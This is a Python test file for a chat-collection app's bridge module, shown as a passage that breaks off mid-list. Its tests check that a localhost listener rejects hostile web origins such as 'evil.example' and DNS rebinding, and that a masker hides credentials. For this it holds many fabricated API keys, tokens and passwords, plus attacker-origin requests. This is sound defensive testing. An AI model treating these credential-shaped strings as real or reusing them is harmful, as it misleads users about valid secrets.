# -*- coding: utf-8 -*-
"""백그라운드 수집 모듈(bridge, websync, local_import, integrations) 테스트
— 사용자 데이터를 건드리지 않게 APPDATA / LOCALAPPDATA / USERPROFILE / HOME 을 임시 폴더로 바꾼 뒤 import

실행: .venv\\Scripts\\python.exe -B tests\\test_collect.py
  · 실제 사이트 접속, AI 호출, claude/codex 실행은 하지 않음 (가짜 페이지·가짜 실행 파일 사용)
  · 브라우저를 실제로 띄우는 검사(LiveBrowserTest)는 MOCHI_LIVE_BROWSER=1 일 때만:
    임시 프로필 + 화면 밖 최소화 창으로 about:blank / data: 주소만 엶
"""
import os
import sys
import tempfile

sys.dont_write_bytecode = True
REAL_ENV = dict(os.environ)             # 실제 브라우저를 띄울 때만 씀 (크롬은 가짜 사용자 폴더 환경에서는 뜨다가 멈춤)
SANDBOX = tempfile.mkdtemp(prefix="mochi_collect_")
for _k, _d in (("APPDATA", "roaming"), ("LOCALAPPDATA", "local"), ("USERPROFILE", "home"), ("HOME", "home")):
    os.makedirs(os.path.join(SANDBOX, _d), exist_ok=True)
    os.environ[_k] = os.path.join(SANDBOX, _d)
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

import http.client          # noqa: E402
import json                 # noqa: E402
import shutil               # noqa: E402
import socket               # noqa: E402
import subprocess           # noqa: E402
import threading            # noqa: E402
import time                 # noqa: E402
import types                # noqa: E402
import unittest             # noqa: E402
from pathlib import Path    # noqa: E402

import bridge               # noqa: E402
import integrations         # noqa: E402
import local_import         # noqa: E402
import settings             # noqa: E402
import websync              # noqa: E402

HOME = Path(SANDBOX) / "home"
assert str(settings.DATA_DIR).startswith(SANDBOX) and str(websync.PROFILE).startswith(SANDBOX)
assert str(integrations.USER_CLAUDE_DIR).startswith(SANDBOX) and str(integrations.CLAUDE_DESKTOP_CFG).startswith(SANDBOX)
# 예전 버전의 고정 포트(47322)는 시험 중에 절대 건드리지 않음: 아무도 듣지 않는 임의 포트로 바꿔 둠 (잡아만 두고 listen 은 안 함)
_DEAD = socket.socket()
_DEAD.bind(("127.0.0.1", 0))
websync.LEGACY_PORT = _DEAD.getsockname()[1]
assert websync.LEGACY_PORT not in (47321, 47322)


def jl(*objs):
    return "".join(json.dumps(o, ensure_ascii=False) + "\n" for o in objs)


# ================================================================ bridge
class BridgeTest(unittest.TestCase):
    def setUp(self):
        bridge.reset_store()
        self.got = []
        self.b = bridge.Bridge(lambda s, t, m: self.got.append((s, t, m)), lambda: "모찌")

    def tearDown(self):
        self.b.stop()

    def msg(self, role, text):
        return {"role": role, "text": text}

    def test_ingest_dedup_and_caps(self):
        same_head = "가" * 500
        n = self.b.ingest({"source": "chatgpt", "title": "제목", "messages": [
            self.msg("user", same_head + " 첫 번째"), self.msg("user", same_head + " 두 번째"),     # 앞 500자가 같아도 다른 메시지
            self.msg("assistant", "답변"), self.msg("user", "x"), self.msg("user", "나" * 5000)]})
        self.assertEqual(n, 3 + 1)                       # 'x' 는 너무 짧아서 빠짐
        self.assertEqual(self.got[0][0:2], ("chatgpt", "제목"))
        self.assertEqual(len(self.got[0][2]), 4)
        self.assertEqual(max(len(m["text"]) for m in self.got[0][2]), 2000)
        lines = [json.loads(x) for x in bridge.INBOX.read_bytes().decode("utf-8").splitlines()]
        self.assertEqual([x["role"] for x in lines], ["user", "user", "assistant", "user"])
        self.assertEqual(self.b.ingest({"source": "chatgpt", "title": "제목", "messages": [self.msg("user", same_head + " 첫 번째")]}), 0)
        self.assertEqual(self.b.ingest("not a dict"), 0)
        self.assertEqual(self.b.ingest({"messages": "nope"}), 0)
        many = [self.msg("user", f"메시지 {i}") for i in range(700)]
        self.assertEqual(self.b.ingest({"source": "claude", "messages": many}), 500)
        self.assertEqual(self.got[-1][2][-1]["text"], "메시지 699")          # 긴 대화는 최근 500개

    def test_prune_keeps_newest_and_legacy_keys(self):
        old = (bridge.MAX_SEEN, bridge.KEEP_SEEN)
        bridge.MAX_SEEN, bridge.KEEP_SEEN = 50, 30
        try:
            for i in range(60):
                self.b.ingest({"source": "s", "messages": [self.msg("user", f"m{i:03d}")]})
            keys = json.loads(bridge.SEEN.read_text(encoding="utf-8"))
            self.assertLessEqual(len(keys), 50)
            newest = [self.msg("user", f"m{i:03d}") for i in range(40, 60)]
            self.assertEqual(self.b.ingest({"source": "s", "messages": newest}), 0)      # 최근 것은 하나도 잊지 않음
            self.assertEqual(self.b.ingest({"source": "s", "messages": [self.msg("user", "m000")]}), 1)   # 가장 오래된 건 잊음
        finally:
            bridge.MAX_SEEN, bridge.KEEP_SEEN = old
        bridge.reset_store()
        bridge.SEEN.write_text(json.dumps([bridge._old_key("chatgpt", "user", "예전 버전에서 받은 말")]), encoding="utf-8")
        bridge._seen = None
        self.assertEqual(self.b.ingest({"source": "chatgpt", "messages": [self.msg("user", "예전 버전에서 받은 말")]}), 0)

    def test_ingest_from_many_threads(self):
        def work(k):
            for i in range(40):
                self.b.ingest({"source": "t", "title": str(k), "messages": [self.msg("user", f"공통 {i}"), self.msg("user", f"고유 {k}-{i}")]})
        ts = [threading.Thread(target=work, args=(k,)) for k in range(6)]
        [t.start() for t in ts]
        [t.join() for t in ts]
        lines = bridge.INBOX.read_bytes().decode("utf-8").splitlines()
        texts = [json.loads(x)["text"] for x in lines]                              # 줄이 섞여 깨지면 여기서 실패
        self.assertEqual(len(texts), 40 + 6 * 40)
        self.assertEqual(len(set(texts)), len(texts))

    def test_inbox_queue(self):
        self.assertEqual(bridge.inbox_next(), ("", None))
        self.assertFalse(bridge.inbox_pending())
        self.b.ingest({"source": "chatgpt", "title": "여행 계획", "messages": [
            self.msg("user", "나는 부산에 살아. " + "가" * 900), self.msg("assistant", "네! " + "나" * 900)]})
        self.b.ingest({"source": "claude", "title": "코드", "messages": [self.msg("user", "파이썬\n질문"), self.msg("unknown", "화면 글")]})
        self.assertTrue(bridge.inbox_pending())
        text, token = bridge.inbox_next()
        rows = text.split("\n")
        self.assertEqual(rows[0], "[ChatGPT · 여행 계획]")
        self.assertTrue(rows[1].startswith("사용자: 나는 부산에 살아.") and len(rows[1]) == len("사용자: ") + 600)
        self.assertTrue(rows[2].startswith("AI: 네!") and len(rows[2]) == len("AI: ") + 150)
        self.assertEqual(rows[3:], ["", "[Claude · 코드]", "사용자: 파이썬 질문", "대화: 화면 글"])
        self.assertEqual(bridge.inbox_next()[0], text)                 # commit 전에는 같은 것을 다시 줌
        self.assertTrue(bridge.inbox_pending())
        # 정리하는 사이에 새 메시지가 들어와도 잃지 않음
        self.b.ingest({"source": "claude", "title": "코드", "messages": [self.msg("user", "나중에 온 말")]})
        bridge.inbox_commit(token)
        self.assertTrue(bridge.inbox_pending())
        text2, token2 = bridge.inbox_next()
        self.assertEqual(text2, "[Claude · 코드]\n사용자: 나중에 온 말")
        bridge.inbox_commit(token2)
        self.assertFalse(bridge.inbox_pending())
        self.assertEqual(bridge.INBOX.stat().st_size, 0)               # 다 정리하면 파일을 비움
        bridge.inbox_commit(token)                                     # 지난 token 을 다시 넘겨도 문제없음
        self.b.ingest({"source": "claude", "messages": [self.msg("user", "비운 뒤에 온 말")]})
        self.assertEqual(bridge.inbox_next()[0], "[Claude]\n사용자: 비운 뒤에 온 말")

    def test_inbox_queue_while_ingesting(self):
        done = threading.Event()

        def feed():
            for i in range(300):
                self.b.ingest({"source": "s", "title": str(i % 7), "messages": [self.msg("user", f"줄 {i:03d}")]})
            done.set()
        got = []

        def drain():
            while True:
                finished = done.is_set()
                text, token = bridge.inbox_next(400)
                if token is None:
                    if finished:
                        return
                    continue
                got.extend(r for r in text.split("\n") if r.startswith("사용자: "))
                bridge.inbox_commit(token)
        ts = [threading.Thread(target=feed), threading.Thread(target=drain)]
        [t.start() for t in ts]
        [t.join(30) for t in ts]
        self.assertEqual(got, [f"사용자: 줄 {i:03d}" for i in range(300)])         # 받는 중에 꺼내도 빠짐·중복 없음
        self.assertFalse(bridge.inbox_pending())

    def test_inbox_budget_and_garbage(self):
        for i in range(30):
            self.b.ingest({"source": "chatgpt", "title": f"대화 {i // 10}", "messages": [self.msg("user", f"{i:02d} " + "다" * 300)]})
        with bridge.INBOX.open("ab") as f:
            f.write(b"{broken json\n" + b"x" * 200_000 + b"\n")
        seen_msgs, rounds = [], 0
        while bridge.inbox_pending():
            text, token = bridge.inbox_next(2000)
            if token is None:
                break
            self.assertLessEqual(len(text), 2000)
            seen_msgs += [r for r in text.split("\n") if r.startswith("사용자: ")]
            bridge.inbox_commit(token)
            rounds += 1
        self.assertEqual([m[5:7] for m in seen_msgs], [f"{i:02d}" for i in range(30)])     # 빠짐·중복 없이 순서대로
        self.assertGreater(rounds, 3)
        self.assertFalse(bridge.inbox_pending())
        # 한도가 아주 작아도 최소 한 개는 꺼냄
        self.b.ingest({"source": "chatgpt", "messages": [self.msg("user", "라" * 500), self.msg("user", "마" * 500)]})
        text, token = bridge.inbox_next(10)
        self.assertEqual(text.count("사용자: "), 1)

    def test_inbox_cap_and_reset(self):
        old = (bridge.MAX_INBOX, bridge.KEEP_INBOX)
        bridge.MAX_INBOX, bridge.KEEP_INBOX = 20_000, 8_000
        try:
            self.b.ingest({"source": "s", "messages": [self.msg("user", "처음 " + "바" * 300)]})
            text, token = bridge.inbox_next()
            for i in range(80):
                self.b.ingest({"source": "s", "messages": [self.msg("user", f"{i:02d} " + "사" * 300)]})
            self.assertLessEqual(bridge.INBOX.stat().st_size, 20_000)                   # 넘치면 오래된 줄부터 버림
            bridge.inbox_commit(token)                                                  # 잘린 뒤에도 token 이 어긋나지 않음
            rows = []
            while True:
                text, token = bridge.inbox_next()
                if token is None:
                    break
                rows += [r for r in text.split("\n") if r.startswith("사용자: ")]
                bridge.inbox_commit(token)
            self.assertEqual(rows[-1][5:7], "79")
            self.assertTrue(all(r[5:7].isdigit() for r in rows))                        # 줄 중간에서 잘린 조각이 없음
            self.assertEqual([int(r[5:7]) for r in rows], list(range(80 - len(rows), 80)))
        finally:
            bridge.MAX_INBOX, bridge.KEEP_INBOX = old
        self.b.ingest({"source": "s", "messages": [self.msg("user", "지우기 전")]})
        text, token = bridge.inbox_next()
        bridge.reset_store()
        self.assertFalse(bridge.INBOX.exists() or bridge.SEEN.exists() or bridge.STATE.exists())
        self.assertEqual(self.b.ingest({"source": "s", "messages": [self.msg("user", "지우기 전")]}), 1)   # 중복 목록도 지워짐
        bridge.inbox_commit(token)                                                       # 지우기 전 token 은 무효
        self.assertTrue(bridge.inbox_pending())

    def test_half_cut_emoji_does_not_break_ingest(self):
        # 페이지 스크립트가 글을 길이로 자르다 이모지를 반으로 자르면 짝 없는 서로게이트가 들어옴 → 예전엔 UnicodeEncodeError
        half = "\ud83d"
        n = self.b.ingest({"source": "chatgpt", "title": "가" * 79 + half, "messages": [
            self.msg("user", "이모지가 잘린 말 " + half), self.msg("unknown", "나" * 1999 + half), self.msg("assistant", "멀쩡한 이모지 \U0001F600")]})
        self.assertEqual(n, 3)
        raw = bridge.INBOX.read_bytes().decode("utf-8")              # 파일이 올바른 UTF-8
        rows = [json.loads(x) for x in raw.splitlines()]
        self.assertEqual(rows[0]["title"], "가" * 79)
        self.assertEqual([r["text"] for r in rows], ["이모지가 잘린 말", "나" * 1999, "멀쩡한 이모지 \U0001F600"])
        self.assertEqual(self.got[0][1], "가" * 79)                   # on_ingest 로 넘기는 값도 정리된 것
        self.assertEqual(self.b.ingest({"source": "chatgpt", "title": "t", "messages": [self.msg("user", "이모지가 잘린 말 " + half)]}), 0)
        self.assertIn("사용자: 이모지가 잘린 말", bridge.inbox_next()[0])

    # ------------------------------------------------------------ HTTP 창구 (임의 포트에서만 시험)
    def start_http(self):
        old = bridge.PORT
        bridge.PORT = 0
        try:
            self.assertTrue(self.b.start())
        finally:
            bridge.PORT = old
        self.assertNotIn(self.b.port, (47321, 47322))
        return self.b.port

    def req(self, port, method, path, body=None, headers=None, host=None):
        c = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
        try:
            c.putrequest(method, path, skip_host=True)
            c.putheader("Host", host or f"127.0.0.1:{port}")
            for k, v in (headers or {}).items():
                c.putheader(k, v)
            if body is not None and "Content-Length" not in (headers or {}):
                c.putheader("Content-Length", str(len(body)))
            c.endheaders()
            if body:
                c.send(body)
            r = c.getresponse()
            return r.status, dict(r.getheaders()), r.read()
        finally:
            c.close()

    def test_http_listener_rules(self):
        port = self.start_http()
        self.assertEqual(self.b.server.server_address[0], "127.0.0.1")
        body = json.dumps({"source": "chatgpt", "title": "t", "messages": [{"role": "user", "text": "확장에서 온 말"}]}).encode("utf-8")
        ext = {"Origin": "chrome-extension://abcdefgh", "Content-Type": "application/json"}
        # 웹페이지가 보낸 요청은 전부 거절 (단순 요청 형태 포함)
        for origin in ("https://evil.example", "http://127.0.0.1:%d" % port, "null"):
            for ctype in ("application/json", "text/plain"):
                st, hd, _ = self.req(port, "POST", "/ingest", body, {"Origin": origin, "Content-Type": ctype})
                self.assertEqual(st, 403, (origin, ctype))
                self.assertNotIn("Access-Control-Allow-Origin", hd)
            self.assertEqual(self.req(port, "GET", "/ping", headers={"Origin": origin})[0], 403)
            st, hd, _ = self.req(port, "OPTIONS", "/ingest", headers={"Origin": origin})
            self.assertEqual(st, 403)
            self.assertNotIn("Access-Control-Allow-Origin", hd)
        self.assertEqual(self.got, [])
        self.assertEqual(self.req(port, "POST", "/ingest", body, ext, host="evil.example:%d" % port)[0], 403)   # DNS 리바인딩
        # 확장 프로그램은 통과, 와일드카드 CORS 는 없음
        st, hd, raw = self.req(port, "POST", "/ingest", body, ext)
        self.assertEqual((st, json.loads(raw)), (200, {"ok": True, "new": 1}))
        self.assertEqual(hd.get("Access-Control-Allow-Origin"), "chrome-extension://abcdefgh")
        self.assertEqual(self.got[0][2][0]["text"], "확장에서 온 말")
        st, hd, raw = self.req(port, "GET", "/ping", headers={"Origin": "chrome-extension://abcdefgh"})
        self.assertEqual((st, json.loads(raw)), (200, {"ok": True, "name": "모찌"}))
        st, hd, _ = self.req(port, "OPTIONS", "/ingest", headers={"Origin": "chrome-extension://abcdefgh"})
        self.assertEqual((st, hd.get("Access-Control-Allow-Origin")), (204, "chrome-extension://abcdefgh"))
        # JSON 본문만, 2 MB 까지만
        self.assertEqual(self.req(port, "POST", "/ingest", body, {"Content-Type": "text/plain"})[0], 415)
        self.assertEqual(self.req(port, "POST", "/ingest", b"[1,2]", {"Content-Type": "application/json"})[0], 400)
        self.assertEqual(self.req(port, "POST", "/ingest", b"{oops", {"Content-Type": "application/json"})[0], 400)
        self.assertEqual(self.req(port, "POST", "/ingest", b"", {"Content-Type": "application/json", "Content-Length": "3000000"})[0], 413)
        self.assertEqual(self.req(port, "POST", "/other", body, ext)[0], 404)
        self.b.stop()
        with self.assertRaises(OSError):
            socket.create_connection(("127.0.0.1", port), timeout=1).close()

    def test_failed_start_leaves_ingest_usable(self):
        blocker = socket.socket()
        blocker.bind(("127.0.0.1", 0))
        blocker.listen(1)
        old = bridge.PORT
        bridge.PORT = blocker.getsockname()[1]
        try:
            self.assertFalse(self.b.start())
        finally:
            bridge.PORT = old
            blocker.close()
        self.assertIsNone(self.b.server)
        self.assertEqual(self.b.ingest({"source": "s", "messages": [self.msg("user", "포트 없이도 됨")]}), 1)

    def test_inbox_text_has_secrets_masked(self):
        token = "ghp_" + "a1B2" * 9
        self.b.ingest({"source": "chatgpt", "title": "배포 설정 password: Zx9kLm2Q", "messages": [
            self.msg("user", "배포 서버 설정 좀 도와줘. 나는 매주 금요일에 배포하고 DB 비번은 pw-1234, 포트는 5432야"),
            self.msg("user", token),                                             # 통째로 비밀값인 줄
            self.msg("assistant", "네, 토큰은 " + token + " 이군요. 안전한 곳에 보관하시고 다른 사람에게 보여주지 마세요. 필요하면 새로 발급받는 방법도 알려드릴게요"),
            self.msg("unknown", "가" * 590 + " " + token)]})                      # 자르는 자리(300자) 뒤에 있는 값
        raw = bridge.INBOX.read_bytes().decode("utf-8")
        self.assertIn("pw-1234", raw)                                            # 파일에는 원문 그대로 (이 PC 안)
        text, tok = bridge.inbox_next()
        rows = text.split("\n")
        self.assertEqual(rows[0], "[ChatGPT · 배포 설정 password: [가림]]")
        self.assertEqual(rows[1], "사용자: 배포 서버 설정 좀 도와줘. 나는 매주 금요일에 배포하고 DB 비번은 [가림], 포트는 5432야")
        self.assertTrue(rows[2].startswith("AI: 네, 토큰은 [가림] 이군요"))
        self.assertEqual(len(rows), 4)                                           # 통째로 비밀값이던 줄은 빠짐
        for secret in ("pw-1234", "Zx9kLm2Q", "ghp_", "a1B2"):
            self.assertNotIn(secret, text)
        bridge.inbox_commit(tok)
        self.assertFalse(bridge.inbox_pending())
        # 비밀값뿐인 메시지만 남아 있으면 조용히 넘김
        self.b.ingest({"source": "claude", "messages": [self.msg("user", "sk-ant-api03-" + "x9Yz" * 20)]})
        self.assertEqual(bridge.inbox_next(), ("", None))
        self.assertFalse(bridge.inbox_pending())

    def test_inbox_text_masks_chained_keywords_and_config_names(self):
        # 검토에서 그대로 새어 나갔던 글: 열쇠 낱말이 이어진 것, 이름 안에 붙은 것, 아이디 없는 주소, 숫자뿐인 인증키
        self.b.ingest({"source": "chatgpt", "title": "t", "messages": [
            self.msg("user", "우리 서버 the secret token is abc123def456 이고 access token secret: Zx9Kq2Lm8Pw4Rt6Y 야. "
                             "그리고 PGPASSWORD=postgres_pw_2024 로 접속해. dbPassword: Qwerty!23456"),
            self.msg("user", "redis://:onlypassword123@redis.local:6379 로 붙고 인증키: 1234-5678-9012-3456 넣어. 나는 부산에 살아")]})
        text = bridge.inbox_next()[0]
        for secret in ("abc123def456", "Zx9Kq2Lm8Pw4Rt6Y", "postgres_pw_2024", "Qwerty!23456", "onlypassword123", "1234-5678"):
            self.assertNotIn(secret, text)
        self.assertIn("우리 서버 the secret token is [가림] 이고", text)
        self.assertIn("나는 부산에 살아", text)


# ================================================================ 비밀값 가리기 (bridge.mask_secrets — local_import 도 같은 것을 씀)
_HEX32 = "9f8e7d6c5b4a39281706f5e4d3c2b1a0"
# (글, 결과에 남으면 안 되는 조각) — 전부 지어낸 값
MASK_SECRET = [
    ("DB 비번은 pw-1234, 토큰은 ghp_" + "a1B2" * 9, "pw-1234 ghp_ a1B2"),
    ("OPENAI_API_KEY=sk-proj-" + "Ab3d" * 12, "sk-proj Ab3dAb3d"),
    ("키는 sk-ant-api03-" + "x9Yz" * 20 + " 이야", "sk-ant x9Yz"),
    ("gho_" + "Q7w8" * 9 + " 이걸로 로그인해", "gho_ Q7w8"),
    ("github_pat_11ABCDEFG0" + "aB3_" * 15, "github_pat_ aB3_aB3_"),
    ("AWS 키 AKIAIOSFODNN7EXAMPLE 로 접속", "AKIAIOSFODNN7EXAMPLE"),
    ("슬랙 봇 토큰 xoxb-123456789012-1234567890123-" + "AbCd" * 6, "xoxb- AbCdAbCd"),
    ("구글 맵 키 AIzaSy" + "D4e5" * 8 + "F 넣어줘", "AIzaSy"),
    ("세션 eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dBjftJeZ4CVPmB92K27uhbUJU1p1r_wW1gFWFOEjXk 만료됨", "eyJhbGci dBjftJeZ"),
    ("-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA1234567890abcdef\n-----END RSA PRIVATE KEY-----", "MIIEpAIB"),
    ("client key: " + _HEX32, _HEX32),
    ("API 키 " + _HEX32 + " 로 호출", _HEX32),
    ("aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY", "wJalrXUtnFEMI"),
    ("password: hunter2hunter2", "hunter2hunter2"),
    ("password=Tr0ub4dor&3 로 들어가", "Tr0ub4dor"),
    ("my password is correcthorse99", "correcthorse99"),
    ("MYSQL_PWD=rootpass123", "rootpass123"),
    ("비밀번호는 qwer1234!야", "qwer1234"),
    ("비번: abcdef", "abcdef"),
    ("와이파이 비밀번호 mochi2026house", "mochi2026house"),
    ("관리자 암호: 19900101", "19900101"),
    ("토큰은 a8f3k2j9x7q1 이야", "a8f3k2j9x7q1"),
    ("secret = \"my-s3cret-value\"", "my-s3cret-value"),
    ("시크릿: kR7pQ2mX", "kR7pQ2mX"),
    ("api key: 12ab34cd56ef", "12ab34cd56ef"),
    ("api_key=live_9876543210", "live_9876543210"),
    ("apikey: zzTop12345", "zzTop12345"),
    ("인증키는 KR-9981-AB77 이에요", "KR-9981-AB77"),
    ("\"password\": \"p@ssw0rd!!\",", "p@ssw0rd"),
    ("Authorization: Bearer abcDEF123456ghiJKL", "abcDEF123456ghiJKL"),
    ("DB 주소 postgres://admin:Sup3rS3cret@db.internal:5432/app", "Sup3rS3cret"),
    ("id: mochi / pw: cat12345", "cat12345"),
    ("https://api.example.com/v1/data?token=abc123def456&page=2 호출해", "abc123def456"),
    ("비밀번호: 고양이1234", "고양이1234"),
    ("넷플릭스 비번 뭐였지? netflix2024! 맞나", "netflix2024"),              # 낱말 바로 뒤가 아니라 조금 떨어진 값
    ("비번 알려줄게: tiger-lily-88", "tiger-lily-88"),
    ("Password123! 이게 내 비번이야", "Password123"),                        # 값이 앞에 온 경우
]
# 한 글자도 바뀌면 안 되는 평범한 글
MASK_PLAIN = [
    "비밀번호를 바꿔야 해", "토큰 가격이 올랐다", "비밀번호 재설정했어요", "비밀번호가 틀렸다고 나와", "토큰이 만료됐어",
    "토큰 200000개 넘으면 잘라줘", "max_tokens=4096 으로 해줘", "토큰 limit 이 얼마야?", "the password is incorrect",
    "password requirements are strict", "secret santa 선물 뭐가 좋을까", "암호화 알고리즘은 AES256으로 해줘",
    "내 생일은 1994-03-15 이야", "2026-11-28 오후 3시에 회의 있어", "내 번호는 010-1234-5678 이야", "사무실 전화 02-555-1234",
    "문서는 https://docs.example.com/guide/authentication/overview 참고해", "토큰 문서: https://example.com/reference/tokens-and-limits",
    "방 번호는 1204호야", "커밋 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b 되돌려줘",
    "파일은 C:\\Users\\me\\AppData\\Local\\Temp\\0f9e8d7c-1b2a-4c3d-8e9f-a0b1c2d3e4f5\\out.txt 에 있어",
    "나는 서울에 살고 고양이 두 마리를 키워", "risk-assessment-framework-document 검토해줘", "비밀번호 2026-11-28에 바꿨어",
    "password: ********", "주문번호 20261128-000123 배송 조회", "pwsh 로 실행해줘", "API 키는 어디서 발급받아?",
    "토큰은 한국어에서 어떻게 세?", "토큰은 claude-3-5-sonnet 기준으로 세줘", "이메일은 mochi.user@example.com 이야", "",
    "비밀번호 재설정 메일을 mochi99@example.com 으로 보내줘", "비밀번호는 8자 이상이어야 한대", "비밀번호 관리자 앱 추천해줘",
    "password 필드 validation 을 zod 로 바꿔줘", "passwordless 로그인 도입하자", "refresh token 로직을 만료 5분 전에 돌게 해줘",
    "계좌번호 110-123-456789 로 보내줘", "https://chatgpt.com/c/6741a2b3-8f4c-800e-9d1a-2b3c4d5e6f70 이 대화 요약해줘",
]
# 검토에서 새어 나간 꼴들 (2차)
MASK_REVIEW = [
    # 열쇠 낱말 뒤에 또 열쇠 낱말: 앞 낱말이 뒤 낱말을 '값'으로 삼키면 진짜 값을 못 봄
    ("the secret token is abc123def456", "abc123def456"), ("token secret: Zx9Kq2Lm8Pw4Rt6Y", "Zx9Kq2Lm8Pw4Rt6Y"),
    ("secret api key: Zx9Kq2Lm8Pw4Rt6Y", "Zx9Kq2Lm8Pw4Rt6Y"), ("secret password: correcthorsebattery", "correcthorsebattery"),
    ("비밀번호 password: hunterhunter", "hunterhunter"), ("암호 비밀번호: hunterhunter", "hunterhunter"),
    ("pw password=correcthorse", "correcthorse"), ("api token secret = 'abcdefghijkl'", "abcdefghijkl"),
    ("토큰 token: abcdefghijkl", "abcdefghijkl"), ("client secret token=Zx9Kq2Lm8Pw4Rt6Y", "Zx9Kq2Lm8Pw4Rt6Y"),
    # 열쇠 낱말이 이름 안에 붙어 있는 설정·코드
    ("PGPASSWORD=postgres_pw_2024 psql -h db", "postgres_pw_2024"), ("\"dbPassword\": \"Qwerty!23456\"", "Qwerty!23456"),
    ("userPassword = \"Qwerty!23456\"", "Qwerty!23456"), ("const clientSecret = \"Zx9Kq2Lm8Pw4Rt6Y\";", "Zx9Kq2Lm8Pw4Rt6Y"),
    ("\"accessToken\": \"Zx9Kq2Lm8Pw4Rt6YZx9Kq2Lm\"", "Zx9Kq2Lm8Pw4Rt6Y"), ("\"refreshToken\":\"1//0gAbCdEfGhIjKlMnOpQrStUv\"", "0gAbCdEfGhIjKl"),
    ("authToken: Zx9Kq2Lm8Pw4Rt6Y", "Zx9Kq2Lm8Pw4Rt6Y"), ("mypassword=Qwerty!23456", "Qwerty!23456"),
    ("SECRET_KEY_BASE=Zx9Kq2Lm8Pw4Rt6Y", "Zx9Kq2Lm8Pw4Rt6Y"), ("JWT_SECRET_KEY_VALUE=Zx9Kq2Lm8Pw4Rt6Y", "Zx9Kq2Lm8Pw4Rt6Y"),
    ("TOKEN_VALUE=Zx9Kq2Lm8Pw4Rt6Y", "Zx9Kq2Lm8Pw4Rt6Y"), ("passwords: Qwerty!23456", "Qwerty!23456"),
    ("DB_PASS=hunter2hunter", "hunter2hunter"), ("ADMIN_PASS=Qwerty!23456", "Qwerty!23456"), ("PASSWORD_1=Qwerty!23456", "Qwerty!23456"),
    ("ftp 접속정보 user=mochi pass=Ftp!Mochi22", "Ftp!Mochi22"), ("os.environ[\"DB_PASSWORD\"] = \"hunter2hunter\"", "hunter2hunter"),
    # ':' '=' 뒤의 숫자뿐인 값·한글 값, 아이디 없는 주소, Basic, curl -u
    ("인증키: 1234-5678-9012-3456", "1234-5678"), ("인증키=987654321", "987654321"), ("토큰: 123456789012", "123456789012"),
    ("token: 12345678", "12345678"), ("secret = 20261128", "20261128"), ("비밀번호: 봄여름가을겨울", "봄여름가을겨울"),
    ("암호: 우리집강아지뽀삐", "우리집강아지뽀삐"), ("secret: 가나다라마바사1!", "가나다라마바사1"),
    ("redis://:onlypassword123@redis.local:6379", "onlypassword123"), ("Authorization: Basic dXNlcjpwYXNzd29yZDEyMzQ1Ng==", "dXNlcjpwYXNz"),
    ("curl -u admin:Passw0rd123 https://example.com", "Passw0rd123"), ("키는 sk-abcdefghijklmnopqrstuvwxyzABCDEFGHIJ 야", "abcdefghijklmnop"),
    # 그 밖에 손보면서 넣은 것: 조사 뒤 글자뿐인 값, 한글이 섞인 값, 조금 떨어진 토큰, 'X로 바꿨어', 따옴표 안의 띄어 쓴 값
    ("비번은 qwertyuiop 야", "qwertyuiop"), ("비밀번호는 correcthorsebatterystaple 입니다", "correcthorsebatterystaple"),
    ("내 비번 mochi사랑해1004 이야", "mochi사랑해1004"), ("새 토큰 발급받았어: 7f3a9c2e1b8d4f6a0c5e", "7f3a9c2e1b8d"),
    ("인스타 비번을 lovely_mochi_0412 로 바꿨어", "lovely_mochi_0412"), ("내 은행 앱 비밀번호 6자리는 739105 야", "739105"),
    ("내 passphrase 는 \"blue coffee table 77\" 이야", "blue coffee table"), ("DB_PASSWORD: \"p4ss w0rd with spaces\"", "p4ss w0rd"),
    ("license key: ABCD-EFGH-1234-5678", "ABCD-EFGH-1234"), ("인증키는 1234-5678-9012-3456", "1234-5678"),
    ("비밀번호:\nhunter2hunter", "hunter2hunter"), ("와이파이 비밀번호\nmochi2026house\n기억해둬", "mochi2026house"),      # 값이 다음 줄에
]
MASK_REVIEW_PLAIN = [
    # 긴 이름·주소·해시가 열쇠 낱말 근처에 있을 뿐인 글 (예전에는 줄째로 빠졌음)
    "인증 서버 주소는 auth-server-production-asia-northeast3-a1.example.com 이야",
    "토큰 갱신은 refresh_access_token_for_user_session_v2 함수에서 해", "비밀 프로젝트 폴더는 secret-project-2026-q4-planning-documents 야",
    "token 관련 커밋은 9f8e7d6c5b4a39281706f5e4d3c2b1a09f8e7d6c 야", "쿠키 굽는 영상 youtube.com/watch?v=dQw4w9WgXcQdQw4w9WgXcQdQw4w9WgXcQ1",
    "키보드 펌웨어 파일명은 keychron_k8_pro_ansi_rgb_v1_03_firmware 야", "키 값이 중복됐어: user_profile_settings_table_primary_key_id_2",
    "인증 화면 스크린샷은 IMG_20261128_123456789012345678901234.jpg", "비번 찾기는 support2.example.com 에서 해",
    # 비밀번호 낱말 근처의 제품·파일 이름
    "비밀번호 바꾸라는 메일이 Office365 에서 왔어", "비밀번호 입력창이 Chrome131 에서 안 떠", "암호 걸린 zip 파일 report2026.zip 열어줘",
    "패스워드 매니저는 1Password 써", "pw 정책은 NIST800-63B 따라가", "비밀번호 최소 길이를 min8chars 로 정했어", "암호 해독 게임 Enigma2 재밌어",
    "비밀번호 관리 앱은 Bitwarden2 가 좋대", "pw 로 시작하는 변수 pwLength8 은 뭐야", "session token 은 redis6 에 저장해",
    "비밀번호를 sha256 으로 해시해서 저장해줘", "access token 유효기간 3600s, refresh 는 1209600s",
    # ':' '=' 뒤에 왔지만 값이 아닌 것: 자료형·자리 채우는 낱말, 다른 값을 가리키는 코드, 개수
    "password: required", "password: string;", "token: undefined 라고 떠", "token: string | null 타입으로 선언해",
    "const token = await getAccessToken(userId);", "password = os.environ['DB_PASSWORD']", "password: process.env.DB_PASSWORD,",
    "API_KEY=${{ secrets.API_KEY }} 로 주입돼", "password=$DB_PASSWORD", "secret: mySecretRef 대신 secretKeyRef 를 써야 해",
    "credentials: include 옵션 켜야 쿠키가 가", "max_tokens=200000", "prompt_tokens: 152340, completion_tokens: 2048",
    "token_count: 123456", "TOKEN_EXPIRE_MINUTES=10080 으로 일주일 유지", "private key 는 ~/.ssh/id_ed25519 에 있어",
    "token = (_epoch, base + end)", "TOKEN = DATA_DIR / \"google_token.json\"", "pageToken=token).execute()", "password=user_password)",
